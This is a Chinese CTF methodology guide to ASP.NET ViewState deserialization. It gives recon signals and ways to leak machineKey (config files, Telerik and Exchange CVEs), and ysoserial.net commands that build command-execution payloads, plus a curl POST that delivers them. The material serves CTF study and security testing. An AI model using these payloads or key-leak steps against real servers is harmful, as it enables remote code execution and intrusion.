---
title: "CTF Web - ASP.NET ViewState 反序列化"
categories: ["web"]
topics:
  - "ViewState 线格式：MAC、加密与分片字段"
  - "machineKey 的泄露路径与判定"
  - "LosFormatter gadget 选择与版本约束"
  - "ysoserial.net 参数对齐与 payload 投放"
  - "Telerik 与 Exchange 的真实组件链"
  - "ASP.NET Core DataProtection 的等价面"
signals:
  - "表单中出现 __VIEWSTATE / __EVENTVALIDATION / __VIEWSTATEGENERATOR"
  - "响应头 X-AspNet-Version: 4.0.30319 或 X-Powered-By: ASP.NET"
  - "Set-Cookie: ASP.NET_SessionId="
  - "__VIEWSTATE 的 base64 值偏长，偏移处出现 ff 01 标记"
  - "WebResource.axd?d=...&t=... 或 Telerik.Web.UI.WebResource.axd?type=rau"
  - "错误页 'Server Error in '/' Application.' 与 ViewStateException: Invalid viewstate"
  - "web.config / web.config.bak / trace.axd 可直接下载"
  - "路径 /owa/ 或 /ecp/ 且响应含 __VIEWSTATE"
load_when: "目标出现上述信号、需要判断 ViewState 能否被伪造或复用 machineKey 时加载本文"
---

# CTF Web - ASP.NET ViewState 反序列化

> **适用版本**：.NET Framework 2.0–4.8（`enableViewStateMac` 在 4.5.2 起被强制为 true）；ASP.NET Core 1.0–9.0 无 ViewState，改看 DataProtection
> **最后更新**：2026-12-13
> **覆盖**：ViewState 线格式与 MAC/加密结构、machineKey 获取、ysoserial.net 参数对齐、Telerik/Exchange 组件链、ASP.NET Core DataProtection 差异
> **参考**：Microsoft Learn（MachineKeySection、ObjectStateFormatter、BinaryFormatter 安全指南）、ysoserial.net、badsecrets

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ViewState 是 WebForms 把控件状态序列化后塞回页面的机制，服务端回传时**默认反序列化**，因此它本质上是一个「客户端可控的序列化入口」。判读的关键不是「有没有 `__VIEWSTATE`」，而是「MAC 和加密有没有开、密钥能不能拿到」。

**判据（看到 X 说明 Y）**

1. 表单里出现 `__VIEWSTATE`（值常以 `/wEP` 或 `dDw` 开头）→ 目标是用 `ObjectStateFormatter` 的 WebForms 页面，末尾那一段就是可被替换的反序列化载荷。
2. `__VIEWSTATEGENERATOR` 与 `__VIEWSTATE` 同时出现 → MAC 覆盖了 generator，伪造时必须逐字复制这个 8 位十六进制值，否则一定报 `Invalid viewstate`。
3. 只有 `__EVENTVALIDATION` 没有 `__VIEWSTATE` 或后者极短 → 页面关了 ViewState，但事件校验仍用同一把 machineKey 签名，改打 `__EVENTVALIDATION` 往往更稳。
4. 响应头 `X-AspNet-Version: 4.0.30319` → 只是 CLR 版本号，不能据此判定框架版本；要看是否 ≤4.5.1 才能评估 `enableViewStateMac=false` 是否还有效。
5. 响应头 `Server: Microsoft-IIS/8.5` / `10.0` 且路径带 `.aspx` → IIS + ASP.NET 的组合，静态文件（`web.config`、`bin/*.dll`、`App_Data/*`）可能被直接下载。
6. `Set-Cookie: ASP.NET_SessionId=` → Session 可用；若页面设置了 `ViewStateUserKey`，它常等于 SessionId，伪造时要带上同一个值。
7. `WebResource.axd?d=...&t=...`（`t` 是 base64 的时间戳）→ 存在 `AssemblyResourceLoader`，同时说明站点引了 ASP.NET AJAX / Telerik，`Telerik.Web.UI` 的具体版本可从脚本引用路径与 `t` 值推断。
8. 报错页出现 `[ViewStateException: Invalid viewstate]` 或 `The input is not a valid Base-64 string` → 服务端确实在验 MAC，任何字节级篡改都会 500，说明必须拿密钥而不是猜格式。
9. `web.config`、`Web.config.bak`、`web.config.old`、`/trace.axd`、`/elmah.axd` 可访问 → 直接读 `<machineKey validationKey="..." decryptionKey="..." />`，命中即通关。
10. 页面里出现 `__VIEWSTATEENCRYPTED` 隐藏域或 `ViewStateEncryptionMode="Always"` → ViewState 已加密，仅拿到 `validationKey` 不够，必须同时有 `decryptionKey`。
11. 目标路径是 `/owa/`、`/ecp/`、`/autodiscover/` 且带 `__VIEWSTATE` → Exchange，直接套 CVE-2020-0688 的固定 machineKey，前提是补丁未打。

**决策（看到 X → 下一步做什么）**

- 有 `__VIEWSTATE` 且偏移处能读到 `ff 01` → 只差 `validationKey`，先找配置泄露，别急着爆破。
- `__VIEWSTATE` 整体高熵、找不到 `ff 01` → 已加密，转去找 `decryptionKey`（`web.config`、镜像层、共享卷）。
- 找到 `machineKey` 且 `validation` 是 `SHA1`/`HMACSHA256` → 直接 ysoserial.net `-p ViewState` 生成，不用管 gadget 兼容性以外的因素。
- 找到 `machineKey` 但 `decryption` 是 `AutoGenerate` 未显式配置 → 该值每次进程重启可能变，payload 要现取现用。
- 拿不到 key 但存在 Telerik → 先探 `Telerik.Web.UI.WebResource.axd?type=rau`，走 CVE-2019-18935 或 CVE-2017-9248 的密钥泄露。
- 目标是 Exchange 且版本在 2010–2019 → 直接 `/ecp/` 的 ViewState 路线，别在 OWA 上耗时间。
- 有上传点且能落 `.ashx`/`.asmx` → 转打 `SoapFormatter`/`BinaryFormatter` 直连端点，绕开 ViewState。
- 全站没有回显、只有延时 → payload 改成 `ping -n 5 127.0.0.1` 或 DNS 外带，先确认执行再换命令。

**补测清单（按序执行，命中即止）**

1. `curl -s http://t/ | grep -o '__VIEWSTATE[^"]*'`，确认字段名与数量（是否分片）。
2. 抓一次正常 POST，比对 `__VIEWSTATEGENERATOR` 是否随页面变化（固定说明可复用）。
3. 请求 `/web.config`、`/web.config.bak`、`/App_Data/`、`/trace.axd`、`/elmah.axd`。
4. 用 `ffuf` 扫 `*.config`、`*.bak`、`*.old`、`*.zip`，IIS 常把源码备份放在同目录。
5. 检查 `X-Powered-By`/`Server` 与页面注释里的 `Telerik.Web.UI, Version=` 版本号。
6. 访问 `/owa/`、`/ecp/`，若 302 到登录页则记录 Exchange 路线。
7. 用下方脚本解一次 base64，打印长度与 `ff01` 命中偏移，确定 MAC 长度。

## 核心知识点

### 线格式：MAC、加密、分片三层

- `ObjectStateFormatter.Serialize()` 输出的是 LOS 流：首字节固定 `0xFF`，第二字节 `0x01`，第三字节是 token。
- token `0x32`（十进制 50）表示 `BinarySerialized`，紧随其后就是 BinaryFormatter 对象图，这是 gadget 真正生效的位置。
- 其余 token 里 `0x0F` 是字符串、`0x10` 是整数、`0x18` 是布尔，解析器要按 token 跳读，不能当纯文本搜。
- MAC 开启时页面把 MAC 与 LOS 拼成一个 blob（.NET Framework 的常见实现是 `<MAC><LOS>`），再整体 base64，所以 `ff01` 不在第 0 字节。
- MAC 长度由 `machineKey` 的 `validation` 决定：`SHA1` 20 字节、`HMACSHA256` 32 字节、`HMACSHA384` 48 字节、`HMACSHA512` 64 字节；`3DES`/`AES` 是加密型校验，长度等于块大小。
- `decryption="AES"` 要求 `decryptionKey` 是 32/48/64 个十六进制字符（128/192/256 位），长度不对会在读取配置时就抛异常。
- MAC 的输入不止 ViewState 字节：还含 `__VIEWSTATEGENERATOR`、`ViewStateUserKey`（若设置）与页面路径，这就是 ysoserial.net 必须传 `--path` 的原因。
- `ViewStateEncryptionMode` 的默认值是 `Auto`：只有页面或控件调用 `RegisterRequiresViewStateEncryption()` 才加密，`Always` 强制加密，`Never` 在老版本才可能真关掉。
- 加密后整个 blob 被 AES/3DES 再包一层，base64 长度对齐到块边界，找不到 `ff01`；此时只有拿到 `decryptionKey` 才能解出并改。
- `maxPageStateFieldLength` 生效时状态被拆成 `__VIEWSTATE`、`__VIEWSTATE1`…，按编号顺序拼接才是完整流，少一段就是 MAC 失败。
- .NET Framework 4.5.2 之后 `enableViewStateMac="false"` 被忽略并强制为 true，所以「老站免签」路线只对 ≤4.5.1 成立。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 明文 + MAC | 偏移 20/32/48 处出现 `ff 01` | 只需 `validationKey` |
| 已加密 | 全 blob 扫描无 `ff 01`，长度按 16 对齐 | 必须拿到 `decryptionKey` |
| 分片 | 提交里有 `__VIEWSTATE1..N` | 按序拼接后再替换 |
| 无 ViewState | 只有 `__EVENTVALIDATION` | 改打事件校验字段 |
| 报错 | `ViewStateException: Invalid viewstate` | 回查 generator / path / UserKey |

```python
import base64, binascii, sys

vs = sys.argv[1]                      # 从 Burp 里复制 __VIEWSTATE 的原始值
raw = base64.b64decode(vs + "=" * (-len(vs) % 4))
print("len:", len(raw), "head:", binascii.hexlify(raw[:4]).decode())

for off in (0, 20, 32, 48, 64):       # ff01 落在哪里，MAC 就在另一侧
    if len(raw) > off + 2 and raw[off] == 0xFF and raw[off + 1] == 0x01:
        print("LOS marker at offset", off, "-> MAC len", off if off else "none")
```

### machineKey 的取得路径

- 首选静态文件：`/web.config`、`/Web.config.bak`、`/bin/`、`/App_Data/`、`/obj/`，IIS 的 `applicationHost.config` 在容器里通常也在镜像层。
- 次选诊断端点：`/trace.axd`（`<trace enabled="true">` 时列出请求）、`/elmah.axd`（异常详情里常带配置片段）、`/Glimpse.axd`。
- 源码/备份泄露：`.git`、`.svn`、`.zip`、`wwwroot.zip`、发布用的 `publish/` 目录，配置常原样打包。
- 容器与编排：`docker inspect` 环境变量、K8s ConfigMap/Secret 挂载的 `web.config`、共享 `machineKey` 的多站点集群。
- Exchange：`C:\Program Files\Microsoft\Exchange Server\V15\ClientAccess\ecp\web.config` 里的 `machineKey` 是全网固定值，CVE-2020-0688 即由此而来。
- Telerik：`Telerik.Web.UI.WebResource.axd?type=rau` 与 `dp` 参数存在密钥泄露（CVE-2017-9248），泄露出的密钥可用来解/造 ViewState。
- 共享 key 的判定：同一集群里两个站点的 `__VIEWSTATE` 用同一 payload 试探，若两边都过 MAC 则 key 相同，打一个即可横向。
- `validation="AES"`/`decryption="3DES"` 是 .NET 2.0 时代配置，遇到时 ysoserial.net 要显式指定 `--decryptionalg`/`--validationalg` 的旧算法名。

```bash
# 拿到 web.config 后先确认算法与 key 长度是否自洽
grep -oE 'validationKey="[0-9A-Fa-f]+"|decryptionKey="[0-9A-Fa-f]+"|validation="[^"]+"|decryption="[^"]+"' web.config
# 输出示例：validationKey="..."（SHA1 需 ≥40 hex） decryptionKey="..."（AES 需 32/48/64 hex）
```

### gadget 选择：LosFormatter 能承载什么

- LosFormatter 最终走 BinaryFormatter，因此 gadget 必须是 `[Serializable]` 或实现 `ISerializable` 的类型，不能是任意 POCO。
- `TypeConfuseDelegate`：用 `Comparison<T>` 委托 + `SortedSet<string>` 触发 `Process.Start`，不依赖额外程序集，ViewState 场景命中率最高。
- `ObjectDataProvider`：`MethodName=Start` + `ObjectType=Process`，需要 `System.Windows.Data`（WindowsBase/PresentationFramework 在 GAC 里），干净的服务器可能缺。
- `TextFormattingRunProperties`：依赖 VS/PowerShell 相关程序集，只在装了开发工具或 Exchange 的机器上稳定，别当首选。
- `ActivitySurrogateSelector` / `ActivitySurrogateDisableTypeCheck`：针对 .NET 4.x 的 `Activity` 类型校验，4.8 上要配合 `--exploitclass` 之类参数，成功率与目标补丁相关。
- `PSObject`、`ToolboxItemContainer`、`AxHostState`、`WindowsIdentity` 等在 ysoserial.net 里都有实现，用 `ysoserial.exe -l` 看当前版本支持的全表再挑。
- gadget 依赖强名程序集版本：同一 payload 在 4.0 与 4.8 上可能因 `mscorlib` 版本不同而 `SerializationException`，所以要在目标同版本环境生成。
- 生成格式要选 `-f LosFormatter`（ViewState 用）而不是 `-f BinaryFormatter`；后者是给裸的 BinaryFormatter 端点用的。

### 参数对齐：path / apppath / generator / userkey

- `--path` 必须与浏览器地址栏的路径逐字一致（含虚拟目录与结尾斜杠差异），它是 MAC 输入的一部分。
- `--apppath` 是 IIS 应用根，虚拟目录部署时填 `/app`，填错会得到「MAC 不匹配」而不是语法错误。
- `--generator` 取页面里 `__VIEWSTATEGENERATOR` 的 8 位十六进制；页面没渲染该字段时留空，但多数 4.x 站点都有。
- 页面设置了 `ViewStateUserKey`（常见绑定 `ASP.NET_SessionId`）时用 `--viewstateuserkey`，否则 payload 一定被拒。
- `--isdebug` 对应 `compilation debug="true"`（调试模式下 MAC 计算路径不同）；`--islegacy` 对应 .NET 1.1 的老格式。
- 目标加密时给 `--decryptionalg=AES --decryptionkey=...`，未加密则**不要**给，多给会生成错误结构。
- `--validationalg` 要与 `machineKey validation=` 完全一致，`SHA1` 与 `HMACSHA1` 在配置里是同一个算法但参数名不同，按 ysoserial.net 的枚举填。

```bash
# 明文+MAC 的 ViewState：只给 validationKey
ysoserial.exe -p ViewState -g TypeConfuseDelegate \
  -c "cmd /c whoami > C:\\inetpub\\wwwroot\\o.txt" \
  --path="/default.aspx" --apppath="/" \
  --generator="8B1F5C0A" \
  --validationalg="SHA1" --validationkey="3A1F...E9" \
  -o base64
```

- 参数对齐链里 `path` 与 `apppath` 同时参与 MAC 时，任何一个字符不同都会整体失配；先用最小 gadget（单步命令）对齐，再换长 payload。

### 组件链：Telerik、Exchange 与上传端点

- Telerik `RadAsyncUpload` 的 `rau` 端点（CVE-2019-18935）：`Telerik.Web.UI.WebResource.axd?type=rau` 接收 JSON，`fileID`/`targetFolder` 等字段在服务端进反序列化，可直接落文件或执行。
- 前置是版本：页面脚本里 `Telerik.Web.UI, Version=2019.1.xxx` 或 `WebResource.axd?t=` 的时间戳能反推版本，版本决定 `rau` 的字段名与加密要求。
- Exchange CVE-2020-0688：`/ecp/` 的 `__VIEWSTATE` 用出厂 `machineKey`，只要目标未打补丁且 `/ecp/` 可达，就能用公开 key 生成 payload 直接执行。
- 上传点若允许 `.ashx`/`.asmx`/`.svc`，说明存在可被调用的处理程序；`SoapFormatter`/`BinaryFormatter` 端点常在这些后缀后面，绕过 ViewState 直接打序列化。
- `.asmx` 的 SOAP body 里 `__type` 与 `BinaryFormatter` 的 `AAEAAAD/////` 前缀都能作为「该端点吃序列化」的判据。
- 组件链的共同前提是「能读到版本 + 能访问端点」，两者缺一时先把信息收集做完整，不要盲打。

- Telerik 的 `Telerik.Web.UI.WebResource.axd` 把 `d` 参数当 ViewState 处理，拿到 machineKey 即可复用同一套 gadget。
- Exchange 的 `/ecp/`、`/owa/` 在特定补丁级把 ViewState 当序列化载体，配合 `__VIEWSTATE` 投递是最常见的组合。

### ASP.NET Core：没有 ViewState，但有 DataProtection

- Core 没有 `__VIEWSTATE`、没有 `machineKey`；等价物是 Data Protection 的 key ring，默认落在 `%LOCALAPPDATA%\ASP.NET\DataProtection-Keys` 或 `PersistKeysToFileSystem` 指定的目录。
- DataProtection 加密后的载荷 base64 常见前缀是 `CfDJ8`，Cookie 认证票据、`TempData`、`__RequestVerificationToken`、防伪 token 都是这个形状。
- key ring 泄露（K8s ConfigMap、共享卷、CI 产物、备份）后，用 `Microsoft.AspNetCore.DataProtection` 直接 `Unprotect` 或伪造票据。
- 伪造要复现 `Purpose` 链（如 `"Microsoft.AspNetCore.Authentication.Cookies.CookieAuthenticationMiddleware"` + scheme 名），只拿到 key 而 purpose 错会解不开。
- Core 里的 `BinaryFormatter` 在新版本默认禁用/移除，Core 目标的序列化面更多是 `System.Text.Json` 的 `$type`、`Newtonsoft` 的 `TypeNameHandling`、`ViewComponent` 参数绑定。
- 反序列化类漏洞在 Core 上仍存在，但入口变成 JSON/MessagePack/gRPC，判据与本文的 ViewState 完全不同，别混用。

- Core 的 key ring 存在 `PersistKeysToFileSystem` 指定的目录，key XML 里是 base64 私钥，拿到即可解密同类 payload。
- 有了 key 就能用 `IDataProtector` 生成 `CfDJ8...` 密文，但它只保护应用自己标记的载荷，不能直接当 ViewState 的 MAC 用。

### 传输损耗：base64 变形、长度上限与分片

- `__VIEWSTATE` 是不能再折行的 base64；`+` 在 query 里被解成空格，是最常见的「内容没变、MAC 却失配」假故障，先 `%2B` 还原再重试。
- 补位 `=` 被 URL 编码、被 HTML 实体化成 `&#61;`、被前端 trim，都会让解码后的字节少 1–2 位，报错位置通常在最后一个块。
- 隐藏字段必须来自**同一次**渲染：`__VIEWSTATE`、`__VIEWSTATEGENERATOR`、`__EVENTVALIDATION`、`__EVENTTARGET` 混用不同请求的字段，是 500 的第一大来源。
- `__VIEWSTATEFIELDCOUNT` 与 `__VIEWSTATE1..N` 是大字段被拆开的写法（MultiView、自定义控件），抓包时别只看第一个字段。
- 老 IIS 的 `maxRequestLength`（模板常设 200KB）与 `maxUrlLength` 会先于应用拒绝，表现为 404/413 而不是 500，容易被误判成「路由不存在」。
- 反向代理另有一套限额：Nginx `client_max_body_size`、Envoy `max_request_bytes`；调大载荷时优先走 POST body 而不是 query 串。
- 被 gzip 过的 ViewState 仍是 base64，但前缀不再是 `AAEAAAD…`；`base64 -d | gunzip -c | xxd` 能看出是否还原成 `ff 01` 头。
- WebForms 的异步回发带 `X-MicrosoftAjax: Delta=true`，只提交变化字段；整套 payload 必须在完整 postback 上投，别在 AJAX 请求里试。
- 同一 base64 串在不同层被反复解码（IIS → 反代 → 应用）：`%252B` 这类双重编码只在中间层做过一次解码时才成立，逐层实测而不是假设。

| 现象 | 常见原因 | 处理 |
| --- | --- | --- |
| 500 且堆栈指向 MAC 校验 | `+`/`=` 被吃掉 | 还原 URL 编码后重新对齐长度 |
| 404 或 413，应用日志无记录 | 反代或 `maxRequestLength` 截断 | 降 payload 尺寸或改走 body |
| 400 说缺少隐藏字段 | 字段跨请求混用 | 同一会话重抓整张表单 |
| 解密报长度非 4 的倍数 | 补位丢失或分片没拼 | 补齐 `=`，按 `FIELDCOUNT` 拼接 |
| 校验通过但不执行 | 投到了 AJAX 子集字段 | 换完整 postback 并补 `__EVENTTARGET` |

## 攻击链与解题流程

### Step 1 确认页面身份与 ViewState 形态

**目的**：确定目标是不是 WebForms、ViewState 是否分片、是否加密，决定后续要凑哪把钥匙。
**命令**：`curl -s http://t/ -o page.html; grep -oE '__VIEWSTATE[0-9]*|__EVENTVALIDATION|__VIEWSTATEGENERATOR' page.html | sort -u`
**失败分支**：页面是 SPA 或 Core 时不会有 `__VIEWSTATE`，转去查 `CfDJ8` Cookie、`$type` JSON、gRPC 端点，别继续在这条线上耗。

### Step 2 判定 MAC 与加密（算偏移、找标记）

**目的**：用 base64 解码后的字节结构判断 MAC 长度与是否加密，避免生成一堆必然 500 的 payload。
**命令**：`python parse_vs.py "$VS"`（脚本见上文，打印长度与 `ff01` 偏移）。
**失败分支**：所有偏移都无 `ff01` 且长度是 16 的倍数 → 判定为加密，回到 Step 1 找 `decryptionKey`；若长度很小（<64B），多半是 `EnableViewState=false`，改打 `__EVENTVALIDATION`。

### Step 3 获取 machineKey（静态文件 → 诊断端点 → 组件泄露）

**目的**：拿到 `validationKey`/`decryptionKey` 与算法名，这是唯一能让服务端接受 payload 的东西。
**命令**：`for p in web.config web.config.bak Web.config.old trace.axd elmah.axd App_Data/ bin/; do curl -s -o /dev/null -w "%{http_code} $p\n" http://t/$p; done`
**失败分支**：全部 404 时转组件路线——`Telerik.Web.UI.WebResource.axd?type=rau` 探版本，或直接试 Exchange 固定 key；仍不行则放弃密钥路线，改找上传点打 `SoapFormatter`。

### Step 4 生成 payload 并做本地自检

**目的**：产出与目标 path/generator/UserKey 完全对齐的 base64 ViewState。
**命令**：`ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c ping -n 5 127.0.0.1" --path="/default.aspx" --apppath="/" --generator="8B1F5C0A" --validationalg="SHA1" --validationkey="..." -o base64`
**失败分支**：本地生成的 payload 在目标上仍报 `Invalid viewstate` → 优先怀疑 `--path` 与真实 URL 不一致、generator 取错、或 `ViewStateUserKey` 未带；逐个变量回退重试，不要换 gadget。

### Step 5 投放与验证（先盲执行，再要回显）

**目的**：确认命令真的执行，再把结果取回来。
**命令**：`curl -s -X POST http://t/default.aspx -d "__VIEWSTATE=$PAYLOAD&__VIEWSTATEGENERATOR=8B1F5C0A&__EVENTVALIDATION=$ORIG" -o /dev/null -w "%{http_code} %{time_total}\n"`
**失败分支**：返回 500 且响应含 `ViewStateException` → MAC 输入不对；返回 200 但无效果 → gadget 不兼容（换 `ObjectDataProvider`/`ActivitySurrogateSelector`）；完全无差异 → 用 DNS/HTTP 外带确认是否被执行。

## 常见变体与绕过

- **machineKey 全量已知**：直接伪造任意 ViewState；判据是自己生成的 payload 与页面原有 payload 的 MAC 长度一致且返回 200。
- **只有 validationKey 未加密**：伪造成立的前提是 `ViewStateEncryptionMode != Always`；判据是 `__VIEWSTATE` 里能找到 `ff01`。
- **`__EVENTVALIDATION` 单点**：页面关了 ViewState 但事件校验仍签名；判据是提交里 `__EVENTVALIDATION` 长度稳定且 `__VIEWSTATE` 极短。
- **Telerik `rau` 端点**：走 `RadAsyncUpload` 反序列化而非 ViewState；判据是 `Telerik.Web.UI.WebResource.axd?type=rau` 返回 JSON 而非 404。
- **Telerik `dp` 密钥泄露（CVE-2017-9248）**：先泄密钥再伪造；判据是 `WebResource.axd?d=` 的 `d` 可被解出结构化明文。
- **Exchange 固定 machineKey（CVE-2020-0688）**：无需泄露即用公开 key；判据是 `/ecp/` 返回带 `__VIEWSTATE` 的登录页且版本在 2010–2019。
- **`enableViewStateMac=false` 老站**：只对 ≤4.5.1 有效；判据是改了 `__VIEWSTATE` 一个字节仍 200 而不是 500。
- **分片字段**：`__VIEWSTATE1..N` 顺序敏感；判据是单独提交首片会被判 MAC 失败，按序拼接才通过。
- **`ViewStateUserKey` 绑定 Session**：payload 必须与受害者 Session 同值；判据是同一个 payload 换 Cookie 后失效。
- **盲打变体**：无回显时用 `ping -n 5 127.0.0.1` 制造延时或 DNS 外带；判据是响应时间出现稳定 5s 差。

- **`+` 被解成空格**：query 传参与 form 解码路径不同；判据是手工把空格换回 `+` 后同一请求从 500 变 200。
- **字段跨渲染混用**：`__EVENTVALIDATION` 来自旧页面；判据是重抓整张表单后请求即恢复正常。

## 工具与脚本模板

- **ysoserial.net**：`-p ViewState` 生成 ViewState payload，`-g` 选 gadget，`-f LosFormatter` 生成裸序列化流，`-l` 列出全部 gadget。
- **ViewGen**：交互式生成 ViewState，适合已知 machineKey 但不想手拼参数的场景。
- **badsecrets**：批量识别泄露的 machineKey 并直接从目标页面确认能否伪造，`python -m badsecrets --url ...`。
- **blacklist3r**：从公开泄露库里比对已知 machineKey，先确认目标是否用了出厂 key。
- **noperator/CVE-2019-18935**：Telerik `rau` 的现成利用，传 `--version` 与 `--target` 即可。
- **dnSpy / ILSpy**：反编译 `bin/*.dll` 找自定义 `Serializable` 类型与 `TypeFilterLevel`，判断 gadget 能否落地。
- **Burp Suite + Repeater**：抓一次正常 POST 后原地替换 `__VIEWSTATE`，比 curl 更容易保留所有隐藏字段。
- **httpx**：`httpx -title -tech-detect -path / -mc 200` 快速筛出 IIS/ASP.NET 资产。
- **ffuf**：`ffuf -w names.txt -u http://t/FUZZ -mc 200,301` 扫配置备份与诊断端点。
- **curl**：手工拼 POST、控制 `Content-Type: application/x-www-form-urlencoded`，观察 500 与耗时。
- **`base64 -d`/python**：快速解 ViewState 看结构，比肉眼猜长度可靠。
- **`grep -oE`**：从 `web.config` 里直接抠 key 与算法名，避免手抄错位。

```python
# 依赖：requests；用途：一次请求抓齐页面隐藏字段并打印结构摘要
import re, base64, requests
s = requests.Session()
html = s.get("http://t/default.aspx", timeout=5).text
fields = dict(re.findall(r'name="(__[A-Z]+[A-Z0-9_]*)"[^>]*value="([^"]*)"', html))
for k, v in fields.items():
    raw = base64.b64decode(v + "=" * (-len(v) % 4)) if v else b""
    print(k, "len_field=", len(v), "len_raw=", len(raw), "head=", raw[:2].hex())
print("generator =", fields.get("__VIEWSTATEGENERATOR"))
```

- **base64 管道**：`base64 -d | gunzip -c | xxd` 三步确认 ViewState 是否被压缩，避免把压缩数据当密文硬啃。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 改一个字节就 500，报 `Invalid viewstate` | MAC 校验生效 | 先拿 key，不要试「改长度/补零」这类玄学 |
| payload 生成成功但目标仍 500 | `--path` 与真实 URL 不一致 | 用浏览器地址栏原始路径，含虚拟目录与结尾斜杠 |
| 报 `The input is not a valid Base-64 string` | 手工拼接时漏了 `=` 或含换行 | 用 `base64.b64encode` 输出，别用 shell 拼接 |
| 拿 `validationKey` 仍失败 | 目标是 `ViewStateEncryptionMode=Always` | 必须补 `decryptionKey`，或改打不加密的 `__EVENTVALIDATION` |
| 换 Cookie 后 payload 失效 | `ViewStateUserKey` 绑定了 Session | 用目标会话的 SessionId 重新生成 |
| Telerik 端点返回 404 | 版本/路径不对或已打补丁 | 从页面脚本取真实版本，确认 `WebResource.axd` 的 `d`/`t` 参数 |
| 命令执行了但看不到输出 | 进程无回显、工作目录无写权限 | 换 `ping` 延时或 DNS 外带先确认，再写可访问目录 |
| 4.8 上 gadget 报 `SerializationException` | 程序集强名版本不匹配 | 在目标同版本环境生成，或换不依赖额外程序集的 gadget |

- 验证：自己生成的 payload 提交后返回 200 且页面正常渲染，才算 MAC 通过。
- 验证：`ping -n 5 127.0.0.1` 让响应时间稳定增加约 5s，才算命令真的执行（排除巧合）。
- 验证：把 `--path` 故意改成 `/x.aspx` 后必定失败，说明 path 确实参与 MAC，参数没白填。
- 验证：用同一 payload 换一个 Session 提交仍成功，才能排除 `ViewStateUserKey` 的干扰。
- 验证：`__EVENTVALIDATION` 与 `__VIEWSTATE` 同时替换都通过，才说明两处用的是同一把 key。
- 验证：目标 500 响应体里没有 `ViewStateException` 而是 `NullReferenceException`，说明 MAC 已过、payload 逻辑有问题，此时才该换 gadget。

## 进阶方向

- 用 `machineKey` 的 `validation="AES"` 老配置复现 encrypt-then-MAC 结构，验证 ysoserial.net 的 `--validationalg` 枚举是否覆盖。
- 研究 `ViewStateUserKey` 与 Session 的绑定细节：Session 过期后 key 是否变化、`SessionIDManager` 自定义实现下的可预测性。
- 对分片 ViewState（`maxPageStateFieldLength`）做边界实验：在分片边界切断，观察服务端拼接逻辑是否产生解析差异。
- 在 ASP.NET Core 上复现 DataProtection key ring 泄露 → 伪造 Cookie 票据的完整链，重点是 `Purpose` 链的复现。
- 把 Telerik `rau` 与 ViewState 两条链在同一目标上做成功率对比，记录版本、补丁与 `TypeFilterLevel` 的影响。
- 研究 `SoapFormatter` 在 `.asmx` 端点上的触发条件（`TypeFilterLevel=Full` 与 `HttpRemoting` 配置）。
- 用 WAF 视角测 ViewState payload 的检测面：长度、熵、base64 中的 `AAEAAAD` 子串是否被规则命中。

- 用标准/URL-safe/无补位三种 base64 变体批量回放，建立目标服务端的解码容错矩阵。

## 参考来源

- Microsoft Learn, Deserialization risks in use of BinaryFormatter and related types：https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-security-guide （访问于 2026-12-13）
- Microsoft Learn, MachineKeySection 类：https://learn.microsoft.com/en-us/dotnet/api/system.web.configuration.machinekeysection （访问于 2026-12-13）
- Microsoft Learn, ObjectStateFormatter 类：https://learn.microsoft.com/en-us/dotnet/api/system.web.ui.objectstateformatter （访问于 2026-12-13）
- Microsoft Learn, LosFormatter 类：https://learn.microsoft.com/en-us/dotnet/api/system.web.ui.losformatter （访问于 2026-12-13）
- GitHub, pwntester/ysoserial.net：https://github.com/pwntester/ysoserial.net （访问于 2026-12-13）
- GitHub, 0xacb/viewgen：https://github.com/0xacb/viewgen （访问于 2026-12-13）
- GitHub, blacklanternsecurity/badsecrets：https://github.com/blacklanternsecurity/badsecrets （访问于 2026-12-13）
- GitHub, noperator/CVE-2019-18935：https://github.com/noperator/CVE-2019-18935 （访问于 2026-12-13）
- OWASP, Deserialization of untrusted data：https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data （访问于 2026-12-13）
